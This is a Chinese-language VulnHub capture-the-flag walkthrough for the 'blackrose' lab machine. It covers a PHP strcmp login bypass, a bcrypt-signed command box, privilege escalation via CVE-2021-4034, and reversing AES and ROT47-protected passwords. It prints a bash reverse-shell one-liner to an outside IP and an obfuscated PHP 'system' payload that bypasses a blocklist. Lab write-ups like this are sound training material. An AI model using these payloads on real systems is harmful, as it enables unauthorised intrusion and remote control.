---
title: "VulnHub · blackrose-1,509"
published: 2024-10-11T13:36:00.000+00:00
description: "这次网络修复非常奇葩，记录一下: 由于没有任何凭据，直接尝试爆破，3306不允许连接，那么重点就是web了 80渗透，扫描基本无果： 用户名枚举，有admin账户： 好吧，完全没有思路过后，我看了WP，目前觉得该靶机可能不太适合我，超纲了，"
category: "VulnHub"
tags: ["Linux", "Bypass"]
draft: false
lang: zh_CN
---
这次网络修复非常奇葩，记录一下:

```
i='
shift 7 = /
/ = .
shift / = :
= = -

```

![](./img-01.webp)

## 端口扫描

![](./img-02.webp)

![](./img-03.webp)

## 渗透

由于没有任何凭据，直接尝试爆破，3306不允许连接，那么重点就是web了

![](./img-04.webp)

80渗透，扫描基本无果：

![](./img-05.webp)

用户名枚举，有admin账户：

![](./img-06.webp)

好吧，完全没有思路过后，我看了WP，目前觉得该靶机可能不太适合我，超纲了，并且后面证明这个地方校验很强，没法枚举。

然后时隔一个月，再次打开这个靶机：

首先是自己注册的账户，进去是没有东西的，也就是说必须要admin用户登录进去，同时也有很明显的用户名枚举，所以是可以知道用户名是admin的：

这里的知识点是，后端采用的是

```
int strcmp(string $str1, string $str2)
```

参数 str1第一个字符串。str2第二个字符串。如果 str1 小于 str2 返回 < 0；如果 str1 大于 str2 返回 > 0；

当这个函数接受到了不符合的类型，这个函数将发生错误，但是在5.3之前的php中，显示了报错的警告信息后，将

只要我们\$_POST[‘password’]是一个

通过拦截修改数据包就可以登录后台：

![](./img-07.webp)

就可以看到如下：

![](./img-08.webp)

然后这里有个输入框：可以执行命令：

但是只能执行whoami，执行其他的就会提示签名错误：

![](./img-09.webp)

![](./img-10.webp)

那么现在就是破解这个签名，看看这个签名写的啥，加密方式为

![](./img-11.webp)

bcrypt的加密网站

[https://www.browserling.com/tools/bcrypt](https://www.browserling.com/tools/bcrypt)

反弹shell语句：

bash -c 'bash -i >& /dev/tcp/192.168.1.137/8888 0>&1'

加密后：

$2a$10$6Epzbo7O.fFihwK9JQ4o.Oa7DhFShfLZJCvQHvh4g7MJcm1LX5l4.

然后直接右键审查元素，然后run即可获得shell:

![](./img-12.webp)

## 提权

so文件可以提权到delx

![](./img-13.webp)

然后接着看了一下，2021-4034提权成功

![](./img-14.webp)

回头再去看作者给的那条路吧：

![](./img-15.webp)

![](./img-16.webp)

根据以往的经验，多半是计划任务或者什么文件或者目录具有修改权限，最后导致提权，我就懒得翻找了，上脚本，然后失败了，这个脚本并没有什么有用信息：

![](./img-17.webp)

数据库密码先收集一下，尝试后，密码没用

howareyoubuddy

![](./img-18.webp)

然后还有一个密钥，破解一下密钥的密码：

![](./img-19.webp)

![](./img-20.webp)

我本来是想着拿着这个密码去试试sudo -l的，但是还是失败了，基本上没思路了，无奈看wp，下面的内容就全是看了wp才做出来的了：

find / -type f -user delx 2>/dev/null

用这个命令帮我们找delx用户的文件：

![](./img-21.webp)

然后运行，貌似是要输密码的意思，由于是程序，所以可以逆向获得密码：

![](./img-22.webp)

反编译看一下吧：

![](./img-23.webp)

反编译出来的代码解释如下，其实就是个对比程序：

![](./img-24.webp)

这一串是aes加密的内容，其实下面的步骤就是aes逐步解密的过程，而且是有密钥的

JqT/3t/ucYLw/dlb6c5PzmQM9lRYjuRIPgCmcHP+RTE=

![](./img-25.webp)

全部拖出来就是

![](./img-26.webp)

有了AES密钥和aes加密本身，就可以解密了：

得到明文

RkZiPVkvxykJVOmxBmitBPeJXqFuxM

![](./img-27.webp)

那么上一步获得的密码又是用来干什么的呢：

然后接着就又是意想不到的东西了，主页的背景图片，其实仔细观察可以发现是故意隐藏了的，在css里面：

这里面是没有图片链接的：

![](./img-28.webp)

![](./img-29.webp)

img/background-image.jpg，我只能理解为这是作者的小提示吧，但是思路确实不够连贯，有点脑洞和跳脱：

![](./img-30.webp)

把密码输入这里，可以看到password文件：

![](./img-31.webp)

然后又拿到一串密文，这又是什么加密方式呢？

s)M8Z=7|8/&YY-zK5L$.w3Su'Q@nGR

![](./img-32.webp)

算了，邪门儿，没啥逻辑，或者说就是单纯的体力活儿，把所有的都尝试一遍？

加密方式为ROT47，这个加密方式的特征我也搜了一下，不太好判断，一堆CTF古典密码，邪门儿得很

DX|g+lfMg^U**\Kzd{S]Hb$FV"o?v#

![](./img-33.webp)

根据最开始工具运行的提示，应该知道这是yourname的密码：

![](./img-34.webp)

第一个user.txt

![](./img-35.webp)

再次提权：

![](./img-36.webp)

然后这里我觉得又说不通了，这里是没有权限知道这个程序是干什么的，读取文件，还是读取文件再执行，没权限拿到源码，然后逆向啥的嘛，

这里是写一个php文件，然后执行命令，有一些限制，得慢慢尝试：

echo "<?php (sy.(st).em)('/bin/sh'); ?>" >1.php

![](./img-37.webp)

再来进行代码分析，这个blackrose居然是个python 脚本：

![](./img-38.webp)

这里解答了我上面的疑惑，只要绕过上面的禁用名单，并且正常执行即可：

![](./img-39.webp)